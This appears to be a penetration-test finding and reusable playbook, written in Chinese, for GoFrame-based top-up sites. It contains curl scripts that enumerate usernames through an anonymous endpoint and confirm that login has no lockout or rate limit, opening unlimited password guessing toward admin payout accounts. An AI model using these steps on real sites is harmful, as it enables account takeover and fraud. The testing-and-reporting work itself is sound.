# /frontend-api/login 零失败计数 / 零锁定 / 零限速 + /frontend-api/exchange 用户名存在性 oracle = 无限次在线口令验证通道

## 0. 适用面

- 目标形态：自研会员/代充站，`Server: GoFrame HTTP Server`，API 前缀 `/frontend-api/*`，前端 SPA `/user-new/`，会话头族 `share-session` / `share-device`。
- 本题材同族站点（同 GoFrame `/frontend-api` 网关）均可套用，先做 §1 指纹与 §2 开关自证。
- 纪律：≤50 发/入口、≤5 分钟、串行 ≥3s；只做弱凭据验证，不做字典规模撞库、不做 DoS。

## 1. 前置条件

- 零账号零凭据：登录接口本身匿名可达。
- `curl --noproxy '*'` 直连（走平台 mitm 代理会改写响应，是本类第一大假阴性来源）。
- 需要一个公开用户名；可由 §2 的 exchange oracle 零成本获得（用户名是注册时自选的公开标识）。
- 成功基线（用于对照）：`{"code":1,"msg":"登陆成功"}` + `Set-Cookie: share-session=...`。

## 2. 用户名存在性 oracle（免鉴权，零成本）

`POST /frontend-api/exchange` 的 body 只认 `userToken`（即明文用户名），无需任何会话：

```bash
B='http://<IP>:38300'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
J='Content-Type: application/json'
post() { curl -sS --noproxy '*' -A "$UA" -X POST -H "$J" -d "$2" "$B$1" -o b.bin -w '[%{http_code} %{size_download}B md5=' ; md5sum b.bin | cut -d' ' -f1 | tr -d '\n'; echo ']'; cat b.bin; echo; }

post /frontend-api/exchange '{"userToken":"admin","redemptionCode":"zz12345678"}'
# 存在 → 200 / 52B / {"code":0,"msg":"瞎猜兑换码是不对的哦～"}
post /frontend-api/exchange '{"userToken":"zzbogus_no_such_user","redemptionCode":"zz12345678"}'
# 不存在 → 200 / 40B / {"code":0,"msg":"用户名不存在！"}
```

判据：**52B vs 40B 字节可分、各自 md5 稳定**。这是服务端真按 body 用户名查库的证据（不是兜底文案）。

## 3. 登录失败面：无计数 / 无锁定 / 无验证码 / 无限速

```bash
post /frontend-api/login '{"userToken":"admin","password":"zzWrongBaseline_a434390e","token":""}'
# → 200 / 49B / md5=fcc0896b  {"code":0,"msg":"用户不存在或密码错误"}
```

四条判据同时成立才算命中：

1. **响应无差分**：对已存在账号（admin）与不存在账号投错口令，响应同为 49B `用户不存在或密码错误`；对 ppchat/pumpkin/administrator/manager/operator 各 1 发亦逐字节相同 → 登录面本身不是 oracle（存在性走 §2）。
2. **无失败计数**：响应体无「剩余尝试次数」类字段、无锁定提示。
3. **无锁定**：同一真实账号 `admin` 连续 9 次错口令，响应逐字节不变（md5 恒为 `fcc0896b`），零漂移、零锁定分支。
4. **无限速**：全轮 45 发串行（间隔 ≥3.2s）零 429、零 `Retry-After`、零验证码挑战。

## 4. 服务端开关自证（0 发包，取既有落盘）

```bash
curl -sS --noproxy '*' "$B/frontend-api/getLoginConfig"
```

```json
{"code":1,"data":{"backendVersion":"20261112003120","isEnableLoginTurnstile":false,
 "isEnableRegisterTurnstile":false,"turnstileSiteKey":"","isEnabledQuickStart":true,
 "isEnableRegister":true,"siteName":"..."}}
```

`isEnableLoginTurnstile=false` + 空 `turnstileSiteKey` 与实测无验证码一致。
注意 `isEnabledQuickStart=true`：该端点是快启动登录等价端点，与此处 `login` 共用 `{userToken,password,token}` 契约且同样无锁定 → **一个入口被封不等于通道关闭，必须同时测。**

## 5. 影响链与定级依据

- 该站管理面四条路由（`withdrawPages` / `withdrawAudit` / `genRedemption` / `withdrawExchange`）只认 `userType==2`。
  ⇒ 拿到任一 `userType==2` 账号的会话，等价于「**后台直接出款**」原语。
- 本条坐实的是这条链的**前置条件**：用户名可枚举 + 登录侧零防护 = 无限次在线口令验证通道。
- 本轮 23 组站点/品牌派生弱口令全阴，**未取得任何账号**，因此按 medium 上报（防护缺失 + oracle），不按 high。

## 6. 判读速查

| 输入 | 期望 | 结论 |
|---|---|---|
| GET /frontend-api/getLoginConfig | 200，`isEnableLoginTurnstile:false` | 无验证码（前提） |
| POST /exchange 存在用户名 | 200 / **52B** | 用户名存在 |
| POST /exchange 不存在用户名 | 200 / **40B** | 用户名不存在 |
| POST /login 存在账号 + 错口令 | 200 / **49B** / md5 固定 | 无差分、无计数 |
| 同账号连打 9 次 | 同上，逐字节不变 | **无锁定** |
| 45 发串行 | 零 429 / 零 Retry-After | **无限速** |
| POST /login 正确口令 | 200 / 31B `{"code":1,"msg":"登陆成功"}` + share-session | 命中（唯一成功判据） |

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部 401 / 响应被改写 | 走了本机或平台代理；必须 `--noproxy '*'` |
| 换用户名后响应 56B `用户验证失败` | 打错了端点（那是 /exchange 的匿名空体基线），不是 login |
| 出现 429 或验证码 | 站点确实有防护 → 本条不成立，记录并停止，不要尝试绕过式加压 |
| 账号不存在时也返回同一文案 | 正常（登录面统一文案是好的实践）；存在性判断必须走 §2 oracle |
| 只测一个账号就下结论 | 必须另取 2~3 个真实账号交叉对照，排除单账号特例 |

## 8. 边界

- 未取得任何账号、未进入后台、未触发任何出款/调账动作。
- 只做弱凭据验证（23 组站点/品牌派生口令），未做字典规模撞库、未做密码强度验证、未做 DoS。
- 防护缺失的严重度按 medium：单独不可直接接管，但与「管理面只认 userType==2」叠加即构成后台出款原语的前置。